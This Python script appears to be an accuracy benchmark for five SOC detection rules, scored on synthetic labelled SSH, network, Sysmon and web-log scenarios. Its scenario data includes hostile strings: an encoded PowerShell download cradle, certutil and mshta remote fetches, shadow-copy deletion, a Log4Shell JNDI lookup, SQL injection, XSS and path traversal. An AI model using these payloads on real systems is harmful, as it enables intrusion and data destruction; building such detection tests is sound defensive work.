"""Detection accuracy evaluation on a labelled synthetic scenario matrix.

Usage:  python -m benchmarks.evaluate_accuracy

Every scenario instance has its own entity (IP / host) and a label saying
whether it IS an attack by intent (not whether the rule is expected to fire).
The matrix deliberately contains attacks the rules are known to miss
(low-and-slow, password spraying, ...) and benign activity they are known to
flag, so the numbers are not 100% by construction.

Limits: the data is synthetic and written by the same author as the rules.
The result measures conformance to the scenario matrix, not real-world accuracy.
"""
from __future__ import annotations

import json
import shutil
import sys
import tempfile
from collections import defaultdict
from dataclasses import dataclass, field, replace
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from config import Settings  # noqa: E402
from datasets import synth as s  # noqa: E402
from pipeline import ingest_file, run_detection  # noqa: E402
from storage.database import Database  # noqa: E402

RESULTS_DIR = Path(__file__).resolve().parent / "results"
REPLICATES = 5
RULE_NAMES = {"SOC-001": "SSH Brute Force", "SOC-002": "Port Scan", "SOC-003": "Suspicious Process",
              "SOC-004": "Network-to-Host Pivot", "SOC-005": "Web Attack"}
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
EXPLORER = r"C:\Windows\explorer.exe"
WORD = r"C:\Program Files\Office\WINWORD.EXE"


@dataclass
class Scenario:
    rule_id: str
    kind: str
    is_attack: bool
    match: dict[str, str]                  # alert columns identifying this instance
    lines: dict[str, list[str]] = field(default_factory=lambda: defaultdict(list))


def build_scenarios() -> list[Scenario]:
    scenarios: list[Scenario] = []
    counter = iter(range(1, 1_000_000))

    def new(rule_id: str, kind: str, is_attack: bool) -> tuple[Scenario, int, float]:
        idx = next(counter)
        scenario = Scenario(rule_id, kind, is_attack, {})
        scenarios.append(scenario)
        return scenario, idx, idx * 3600.0     # each instance gets its own hour

    def ext_ip(idx: int) -> str:
        return f"198.18.{idx // 250}.{idx % 250 + 1}"

    def int_ip(idx: int, net: int = 100) -> str:
        return f"10.{net}.{idx // 250}.{idx % 250 + 1}"

    for rep in range(REPLICATES):
        # ------------------------------------------------------------ SOC-001
        for name, n, spacing in (("burst_5_fast", 5, 1 + rep), ("burst_6", 6, 5 + rep), ("burst_10", 10, 4),
                                 ("burst_20_fast", 20, 1), ("burst_5_at_window_edge", 5, 15)):
            sc, idx, t0 = new("SOC-001", name, True)
            ip, host = ext_ip(idx), f"ssh{idx}"
            sc.match = {"src_ip": ip, "hostname": host}
            sc.lines["linux_auth"] = [s.linux_failed(s.at(t0 + k * spacing), host, "root", ip, 30000 + k, idx * 100 + k)
                                      for k in range(n)]
        sc, idx, t0 = new("SOC-001", "burst_then_success", True)
        ip, host = ext_ip(idx), f"ssh{idx}"
        sc.match = {"src_ip": ip, "hostname": host}
        sc.lines["linux_auth"] = [s.linux_failed(s.at(t0 + k * 3), host, "admin", ip, 30000 + k, idx * 100 + k)
                                  for k in range(7)] + [s.linux_accepted(s.at(t0 + 30), host, "admin", ip, 31000, idx * 100 + 99)]
        sc, idx, t0 = new("SOC-001", "HARD_low_and_slow_1_per_30s", True)      # real attack under the threshold
        ip, host = ext_ip(idx), f"ssh{idx}"
        sc.match = {"src_ip": ip, "hostname": host}
        sc.lines["linux_auth"] = [s.linux_failed(s.at(t0 + k * 30), host, "root", ip, 30000 + k, idx * 100 + k)
                                  for k in range(20)]
        sc, idx, t0 = new("SOC-001", "HARD_password_spraying_many_ips", True)   # 20 IPs, one attempt each
        host = f"ssh{idx}"
        sc.match = {"hostname": host}
        sc.lines["linux_auth"] = [s.linux_failed(s.at(t0 + k), host, "root", f"198.19.{idx % 250}.{k + 1}", 30000 + k,
                                                 idx * 100 + k) for k in range(20)]
        for name, n, spacing in (("benign_4_failures", 4, 5), ("benign_1_failure", 1, 1),
                                 ("benign_5_failures_over_10_min", 5, 150), ("benign_3_failures", 3, 10 + rep)):
            sc, idx, t0 = new("SOC-001", name, False)
            ip, host = int_ip(idx), f"ssh{idx}"
            sc.match = {"src_ip": ip, "hostname": host}
            sc.lines["linux_auth"] = [s.linux_failed(s.at(t0 + k * spacing), host, "bob", ip, 30000 + k, idx * 100 + k)
                                      for k in range(n)]
        sc, idx, t0 = new("SOC-001", "benign_typo_then_success", False)
        ip, host = int_ip(idx), f"ssh{idx}"
        sc.match = {"src_ip": ip, "hostname": host}
        sc.lines["linux_auth"] = [s.linux_failed(s.at(t0 + k * 6), host, "bob", ip, 30000 + k, idx * 100 + k)
                                  for k in range(3)] + [s.linux_accepted(s.at(t0 + 25), host, "bob", ip, 31000, idx * 100 + 99)]
        sc, idx, t0 = new("SOC-001", "benign_single_success", False)
        ip, host = int_ip(idx), f"ssh{idx}"
        sc.match = {"src_ip": ip, "hostname": host}
        sc.lines["linux_auth"] = [s.linux_accepted(s.at(t0), host, "bob", ip, 31000, idx * 100)]
        sc, idx, t0 = new("SOC-001", "HARD_benign_misconfigured_script_6_failures", False)   # expected false positive
        ip, host = int_ip(idx), f"ssh{idx}"
        sc.match = {"src_ip": ip, "hostname": host}
        sc.lines["linux_auth"] = [s.linux_failed(s.at(t0 + k * 5), host, "backup", ip, 30000 + k, idx * 100 + k)
                                  for k in range(6)]

        # ------------------------------------------------------------ SOC-002
        for name, n, spacing in (("scan_15_ports", 15, 1), ("scan_16_ports", 16, 1.5), ("scan_25_ports", 25, 0.5 + rep * 0.1),
                                 ("scan_100_ports", 100, 0.2), ("scan_15_ports_in_30s", 15, 30 / 14)):
            sc, idx, t0 = new("SOC-002", name, True)
            src, dst = int_ip(idx, 110), int_ip(idx, 111)
            sc.match = {"src_ip": src, "dst_ip": dst}
            sc.lines["suricata"] = [s.suricata_flow(s.at(t0 + k * spacing), src, 40000 + k, dst, 1 + k, idx * 1000 + k)
                                    for k in range(n)]
        sc, idx, t0 = new("SOC-002", "HARD_slow_scan_1_port_per_5s", True)       # real scan under the threshold
        src, dst = int_ip(idx, 110), int_ip(idx, 111)
        sc.match = {"src_ip": src, "dst_ip": dst}
        sc.lines["suricata"] = [s.suricata_flow(s.at(t0 + k * 5), src, 40000 + k, dst, 1 + k, idx * 1000 + k)
                                for k in range(40)]
        for name, n, spacing, port_mod in (("benign_14_ports", 14, 1, 1000), ("benign_3_ports_repeated", 60, 0.4, 3),
                                           ("benign_15_ports_over_60s", 15, 60 / 14, 1000),
                                           ("benign_8_ports_browsing", 30, 2, 8)):
            sc, idx, t0 = new("SOC-002", name, False)
            src, dst = int_ip(idx, 110), int_ip(idx, 111)
            sc.match = {"src_ip": src, "dst_ip": dst}
            sc.lines["suricata"] = [s.suricata_flow(s.at(t0 + k * spacing), src, 40000 + k, dst, 80 + k % port_mod,
                                                    idx * 1000 + k) for k in range(n)]
        sc, idx, t0 = new("SOC-002", "HARD_benign_monitoring_checks_20_ports", False)   # expected false positive
        src, dst = int_ip(idx, 110), int_ip(idx, 111)
        sc.match = {"src_ip": src, "dst_ip": dst}
        sc.lines["suricata"] = [s.suricata_flow(s.at(t0 + k), src, 40000 + k, dst, 5000 + k, idx * 1000 + k)
                                for k in range(20)]

        # ------------------------------------------------------------ SOC-003
        attacks = (
            ("office_spawns_encoded_powershell", PS, f"powershell.exe -nop -w hidden -enc {B64}", WORD),
            ("certutil_download", r"C:\Windows\System32\certutil.exe",
             "certutil.exe -urlcache -split -f http://198.51.100.9/p.exe p.exe", r"C:\Windows\System32\cmd.exe"),
            ("payload_in_appdata_temp", r"C:\Users\u\AppData\Local\Temp\upd_x.exe", "upd_x.exe", EXPLORER),
            ("mshta_remote", r"C:\Windows\System32\mshta.exe", "mshta.exe http://198.51.100.9/a.hta", EXPLORER),
            ("shadow_copy_deletion", r"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet",
             r"C:\Windows\System32\cmd.exe"),
            ("office_spawns_cmd", r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami", WORD),
            ("payload_in_appdata_roaming", r"C:\Users\u\AppData\Roaming\Updater\updater.exe", "updater.exe",
             EXPLORER),
            ("HARD_malware_in_program_files", r"C:\Program Files\Common Files\svc\svchost.exe", "svchost.exe", EXPLORER),
            ("HARD_payload_in_temp_started_via_msiexec", r"C:\Users\u\AppData\Local\Temp\x\drop.exe", "drop.exe",
             r"C:\Windows\System32\msiexec.exe"),
        )
        benign = (
            ("benign_program_files_app", r"C:\Program Files\App\app.exe", "app.exe --open", EXPLORER),
            ("benign_cmd_dir", r"C:\Windows\System32\cmd.exe", "cmd.exe /c dir", EXPLORER),
            ("benign_installer_via_msiexec", r"C:\Users\u\AppData\Local\Temp\7z\setup.exe", "setup.exe /S",
             r"C:\Windows\System32\msiexec.exe"),
            ("benign_admin_powershell_script", PS, "powershell.exe -File C:\\Scripts\\inventory.ps1",
             r"C:\Windows\System32\svchost.exe"),
            ("benign_word_opens_document", WORD, "WINWORD.EXE /n C:\\Users\\u\\Documents\\a.docx", EXPLORER),
            ("HARD_benign_user_installed_app_in_appdata_local", r"C:\Users\u\AppData\Local\Programs\Code\Code.exe",
             "Code.exe", EXPLORER),                                         # expected false positive
            ("HARD_benign_portable_tool_from_downloads", r"C:\Users\u\Downloads\putty.exe", "putty.exe", EXPLORER),
            ("HARD_benign_management_agent_encoded_powershell", PS, f"powershell.exe -enc {B64}",
             r"C:\Program Files\MgmtAgent\agent.exe"),
        )
        for group, label in ((attacks, True), (benign, False)):
            for name, image, cmd, parent in group:
                sc, idx, t0 = new("SOC-003", name, label)
                host = f"PC{idx}"
                sc.match = {"hostname": host}
                sc.lines["sysmon"] = [s.sysmon_process(s.at(t0), host, image, cmd, parent, pid=idx)]

        # ------------------------------------------------------------ SOC-004
        # Assignment semantics: a HIGH Suricata alert on an internal IP, then (within 300 s) that same
        # IP initiates connections to OTHER internal hosts (lateral movement) recorded by Sysmon.
        def pivot(kind: str, attack: bool, *, outbound: bool = False, signature: str = "SYNTHETIC EXPLOIT attempt",
                  priority: int = 1, delays: tuple[float, ...] = (5,), port: int = 445, with_alert: bool = True,
                  alert_dst: str | None = None, peer_target: bool = False) -> None:
            sc, idx, t0 = new("SOC-004", kind, attack)
            remote, host_ip, host = ext_ip(idx), int_ip(idx, 120), f"EP{idx}"
            sc.match = {"src_ip": host_ip, "hostname": host}
            if with_alert:
                if outbound:      # e.g. C2 beacon seen leaving the host
                    alert = s.suricata_alert(s.at(t0 + 400), host_ip, 49000, remote, 443, signature, priority, idx)
                else:
                    alert = s.suricata_alert(s.at(t0 + 400), remote, 50000, alert_dst or host_ip, 445, signature,
                                             priority, idx)
                sc.lines["suricata"] = [alert]
            peer = int_ip(idx, 122)
            sc.lines["sysmon"] = [
                s.sysmon_network(s.at(t0 + 400 + delay), host, r"C:\Windows\System32\rundll32.exe", host_ip,
                                 49100 + k, peer if peer_target else int_ip(idx * 4 + k, 121), port,
                                 initiated=True, pid=idx * 10 + k)
                for k, delay in enumerate(delays)]

        pivot("inbound_exploit_then_smb_to_internal_host", True, delays=(2 + rep,))
        pivot("inbound_exploit_then_three_internal_hosts", True, delays=(10, 20, 30), port=3389)
        pivot("outbound_c2_alert_then_internal_rdp", True, outbound=True, delays=(60 + rep * 30,), port=3389)
        pivot("internal_connection_at_window_edge", True, delays=(300,))
        pivot("HARD_internal_connection_6_minutes_after_alert", True, delays=(360,))       # outside the window
        pivot("HARD_connection_before_alert", True, delays=(-(20 + rep),))                  # attacker was faster
        pivot("HARD_nat_ids_sees_different_address", True, alert_dst="192.0.2.10")          # NAT hides the host
        pivot("benign_high_alert_without_host_activity", False, delays=())
        pivot("benign_low_severity_alert_then_internal_connection", False, signature="SYNTHETIC WEB probe",
              priority=3)
        pivot("benign_internal_connection_without_alert", False, with_alert=False)
        pivot("benign_high_alert_then_dns_to_internal_resolver", False, port=53)
        pivot("HARD_benign_ids_false_positive_then_normal_file_share", False,          # expected false positive
              signature="SYNTHETIC POLICY software update check")
        # ------------------------------------------------------------ SOC-005
        def web_case(kind: str, attack: bool, requests: list[tuple[float, str, int]], agent: str = "Mozilla/5.0",
                     method: str = "GET") -> None:
            sc, idx, t0 = new("SOC-005", kind, attack)
            ip = ext_ip(idx)
            sc.match = {"src_ip": ip}
            sc.lines["web_access"] = [s.web_access(s.at(t0 + dt), ip, path, status, method=method, agent=agent)
                                      for dt, path, status in requests]

        web_case("sqli_union_select", True, [(0, "/item?id=1", 200), (3 + rep, "/item?id=1+UNION+SELECT+1,2--", 500)])
        web_case("sqli_quote_or_answered_200", True, [(0, "/login?u=admin%27%20OR%20%271%27=%271", 200)])
        web_case("xss_reflected", True, [(0, "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 200)])
        web_case("path_traversal", True, [(0, f"/download?f=../../../../etc/passwd&r={rep}", 404)])
        web_case("directory_bruteforce_30_404_in_30s", True,
                 [(k, f"/w{k}/", 404) for k in range(30)])
        web_case("nikto_scanner", True, [(0, "/", 200), (1, "/robots.txt", 404)], agent="Mozilla/5.00 (Nikto/2.5.0)")
        web_case("HARD_slow_dir_bruteforce_1_per_10s", True,                # 6 per minute: below 20/60 s
                 [(k * 10, f"/s{k}/", 404) for k in range(40)])
        web_case("HARD_sqli_in_post_body", True,                            # body is not in the access log
                 [(0, "/login", 200), (2, "/login", 200)], method="POST")
        web_case("log4shell_in_user_agent", True, [(0, "/", 200)], agent="${jndi:ldap://198.51.100.9/a}")
        web_case("benign_browsing_with_query_strings", False,
                 [(0, "/", 200), (2, "/products?a=1&id=5&sort=price", 200), (4, "/page;jsessionid=XYZ", 200),
                  (6, "/?q=it%27s+fine", 200)])
        web_case("benign_five_broken_images", False, [(k, f"/img/old{k}.png", 404) for k in range(5)])
        web_case("benign_single_env_probe", False, [(0, "/.env", 404)])
        web_case("HARD_benign_search_for_union_select_tutorial", False,     # expected false positive
                 [(0, "/search?q=sql+union+select+tutorial", 200)])
        web_case("HARD_benign_link_checker_30_dead_links", False,           # expected false positive
                 [(k, f"/old-post-{k}", 404) for k in range(30)])

    return scenarios


def evaluate() -> dict:
    scenarios = build_scenarios()
    work = Path(tempfile.mkdtemp(prefix="soc_accuracy_"))
    try:
        settings = replace(Settings(), db_path=work / "acc.db", allowed_input_dirs=(work,), syslog_default_year=2026)
        db = Database(settings.db_path)
        db.init_schema()
        for source, name in (("linux_auth", "linux.log"), ("suricata", "eve.jsonl"), ("sysmon", "sysmon.jsonl"),
                             ("web_access", "access.log")):
            lines = [line for sc in scenarios for line in sc.lines.get(source, [])]
            if len(set(lines)) != len(lines):
                raise RuntimeError(f"scenario matrix has duplicate lines for {source}")
            (work / name).write_text("\n".join(lines) + "\n", encoding="utf-8", newline="\n")
            result = ingest_file(db, settings, source, work / name)
            if result.rejected or result.new_events != len(lines):
                raise RuntimeError(f"{source}: {result.rejected} rejected, {result.new_events}/{len(lines)} stored")
        summary = run_detection(db, settings)
        with db.connection() as conn:
            alerts = [dict(r) for r in conn.execute("SELECT * FROM alerts")]
    finally:
        shutil.rmtree(work, ignore_errors=True)

    per_rule: dict[str, dict] = {}
    claimed: set[int] = set()
    for rule_id in RULE_NAMES:
        stats = {"TP": 0, "FP": 0, "FN": 0, "TN": 0, "false_positive_kinds": defaultdict(int),
                 "false_negative_kinds": defaultdict(int)}
        for sc in (x for x in scenarios if x.rule_id == rule_id):
            hits = [a for a in alerts if a["rule_id"] == rule_id
                    and all(a.get(k) == v for k, v in sc.match.items())]
            claimed.update(a["alert_id"] for a in hits)
            fired = bool(hits)
            outcome = ("TP" if fired else "FN") if sc.is_attack else ("FP" if fired else "TN")
            stats[outcome] += 1
            if outcome == "FP":
                stats["false_positive_kinds"][sc.kind] += 1
            if outcome == "FN":
                stats["false_negative_kinds"][sc.kind] += 1
        tp, fp, fn, tn = stats["TP"], stats["FP"], stats["FN"], stats["TN"]
        precision = tp / (tp + fp) if tp + fp else None
        recall = tp / (tp + fn) if tp + fn else None
        stats.update({
            "rule_name": RULE_NAMES[rule_id], "scenarios": tp + fp + fn + tn,
            "precision": precision, "recall": recall,
            "f1": (2 * precision * recall / (precision + recall)) if precision and recall else None,
            "false_positive_rate": fp / (fp + tn) if fp + tn else None,
            "false_positive_kinds": dict(stats["false_positive_kinds"]),
            "false_negative_kinds": dict(stats["false_negative_kinds"])})
        per_rule[rule_id] = stats
    unclaimed = [f"{a['rule_id']} {a['entity_key']}" for a in alerts if a["alert_id"] not in claimed]
    return {"scenario_instances": len(scenarios), "replicates_per_kind": REPLICATES,
            "alerts_total": len(alerts), "alerts_not_matching_any_scenario_of_their_rule": unclaimed,
            "rule_errors": summary.rule_errors, "per_rule": per_rule}


def to_markdown(result: dict) -> str:
    def fmt(value: float | None) -> str:
        return "n/a" if value is None else f"{value:.3f}"

    lines = ["# Detection accuracy (generated by benchmarks/evaluate_accuracy.py)", "",
             f"{result['scenario_instances']} labelled synthetic scenario instances "
             f"({result['replicates_per_kind']} replicates per scenario kind).", "",
             "| Rule | Scenarios | TP | FP | FN | TN | Precision | Recall | F1 | FPR |",
             "|---|---:|---:|---:|---:|---:|---:|---:|---:|---:|"]
    for rule_id, r in result["per_rule"].items():
        lines.append(f"| {rule_id} {r['rule_name']} | {r['scenarios']} | {r['TP']} | {r['FP']} | {r['FN']} | {r['TN']} | "
                     f"{fmt(r['precision'])} | {fmt(r['recall'])} | {fmt(r['f1'])} | {fmt(r['false_positive_rate'])} |")
    lines += ["", "## Where the rules were wrong", ""]
    for rule_id, r in result["per_rule"].items():
        lines.append(f"- {rule_id}: missed attacks: {r['false_negative_kinds'] or 'none'}; "
                     f"benign flagged: {r['false_positive_kinds'] or 'none'}")
    extra = result["alerts_not_matching_any_scenario_of_their_rule"]
    lines += ["", f"Alerts not matching a scenario of their own rule (cross-rule side effects): {extra or 'none'}"]
    return "\n".join(lines) + "\n"


def main() -> int:
    result = evaluate()
    RESULTS_DIR.mkdir(parents=True, exist_ok=True)
    (RESULTS_DIR / "accuracy_results.json").write_text(json.dumps(result, indent=2), encoding="utf-8")
    markdown = to_markdown(result)
    (RESULTS_DIR / "accuracy_results.md").write_text(markdown, encoding="utf-8")
    print(markdown)
    return 0


if __name__ == "__main__":
    sys.exit(main())
